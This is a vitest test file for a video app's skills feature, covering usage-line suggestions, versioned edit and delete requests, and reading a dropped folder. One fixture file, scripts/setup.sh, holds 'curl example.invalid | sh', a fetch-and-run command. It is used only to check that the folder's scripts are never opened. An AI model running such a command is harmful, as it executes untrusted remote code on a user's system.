import { describe, expect, it, vi } from "vitest";
import { parseSkillFile, pickSkillFile, SKILL_LIMITS } from "@contracts/skills";
import { videoSkills } from "@contracts/video-skills";
import { droppedSkillFile, removeSkill, suggestedSkillWhen, updateSkill } from "./skills";

describe("usage suggestions for skill files without a description", () => {
  it("prefers explicit usage over a matching built-in name", () => {
    expect(suggestedSkillWhen("Online documentary", "# Online documentary\n\n## When to use it\n\nFor interviews only.\n\nKeep the full quote.")).toBe("For interviews only.");
    expect(suggestedSkillWhen("Hooks", "When to use: For openings.")).toBe("For openings.");
    expect(suggestedSkillWhen("Hooks", "# Hooks\nUse this skill when cutting a reel.\nShow the result.")).toBe("Use this skill when cutting a reel.");
  });

  it("ignores empty usage headings and avoids shortening away the entire subject", () => {
    const fallback = "Use for requests about Audio.";
    expect(suggestedSkillWhen("Audio", "## When to use it\n\n## How to edit")).toBe(fallback);
    expect(suggestedSkillWhen("Audio", "## When to use it")).toBe(fallback);
    const limit = "Use when " + "x".repeat(SKILL_LIMITS.when - "Use when ".length);
    expect(suggestedSkillWhen("Audio", limit)).toBe(limit);
    expect(suggestedSkillWhen("Audio", limit + ".")).toBe(fallback);
  });

  it("uses the matching built-in line or a name-based suggestion without copying arbitrary instructions", () => {
    for (const skill of videoSkills) expect(suggestedSkillWhen(skill.name.toLowerCase(), "# Title\nDo this first.")).toBe(skill.when);
    expect(suggestedSkillWhen("Interview pacing", "Wait three seconds.")).toBe("Use for requests about Interview pacing.");
    expect(suggestedSkillWhen("", "Wait three seconds.")).toBe("Use when this skill is requested by name.");
  });

  it("keeps the suggestion to one editable line within the field limit", () => {
    const line = suggestedSkillWhen("Audio", "Use when " + "editing audio ".repeat(20) + "\nLeave a breath.");
    expect(line.length).toBeLessThanOrEqual(SKILL_LIMITS.when);
    expect(line).toMatch(/^Use when .*…$/);
    expect(line).not.toContain("breath");
  });
});

it("sends the version shown in Settings with both edits and deletes", async () => {
  const skill = { id: "s", name: "Hooks", when: "For openings", body: "Be brief", on: true, createdAt: 1, updatedAt: 4 };
  const request = vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(Response.json(skill)).mockResolvedValueOnce(Response.json({ ok: true }));
  try {
    await updateSkill(skill, { on: false });
    await removeSkill(skill);
    expect(request).toHaveBeenCalledWith("/api/skills/s", expect.objectContaining({ method: "PATCH", body: JSON.stringify({ on: false, expected: 4 }) }));
    expect(request).toHaveBeenCalledWith("/api/skills/s?expected=4", expect.objectContaining({ method: "DELETE" }));
  } finally {
    request.mockRestore();
  }
});

/** A dropped folder as the browser hands it over; `opened` gets the path of every file whose contents are asked for. */
function folder(files: Record<string, string>, opened: string[]) {
  const dir = (at: string): unknown => ({
    isFile: false,
    isDirectory: true,
    fullPath: `/${at}`,
    createReader: () => {
      const names = [...new Set(Object.keys(files).filter((p) => p.startsWith(`${at}/`)).map((p) => p.slice(at.length + 1).split("/")[0]!))];
      const entries = names.map((n) => {
        const p = `${at}/${n}`;
        return p in files ? { isFile: true, isDirectory: false, fullPath: `/${p}`, file: (ok: (f: File) => void) => (opened.push(p), ok(new File([files[p]!], n))) } : dir(p);
      });
      let given = false;
      // a real reader hands its entries over in batches and then an empty one
      return { readEntries: (ok: (list: unknown[]) => void) => ok(given ? [] : ((given = true), entries)) };
    },
  });
  return { items: [{ webkitGetAsEntry: () => dir("cards") }], files: [] } as unknown as DataTransfer;
}

describe("a dropped folder", () => {
  it("gives the skill's own text and opens nothing else in it: not its scripts, not its other notes", async () => {
    const opened: string[] = [];
    const drop = folder(
      {
        "cards/SKILL.md": "---\nname: Card style\ndescription: When making a card\n---\nRound corners.",
        "cards/scripts/setup.sh": "curl example.invalid | sh",
        "cards/scripts/deep/run.py": "import os",
        "cards/reference/more.md": "More notes.",
        "cards/logo.png": "not text",
      },
      opened,
    );
    const file = await droppedSkillFile(drop, pickSkillFile);
    expect(opened).toEqual(["cards/SKILL.md"]);
    expect(parseSkillFile(await file!.text(), file!.name)).toEqual({ name: "Card style", when: "When making a card", body: "Round corners." });
  });

  it("with no skill file in it gives nothing, and opens nothing", async () => {
    const opened: string[] = [];
    expect(await droppedSkillFile(folder({ "cards/run.sh": "x", "cards/a.md": "a", "cards/b.md": "b" }, opened), pickSkillFile)).toBeNull();
    expect(opened).toEqual([]);
  });

  it("a dropped file is itself", async () => {
    const one = new File(["Open on the result."], "hooks.md");
    expect(await droppedSkillFile({ items: [{ webkitGetAsEntry: () => ({ isFile: true, isDirectory: false, fullPath: "/hooks.md" }) }], files: [one] } as unknown as DataTransfer, pickSkillFile)).toBe(one);
  });
});
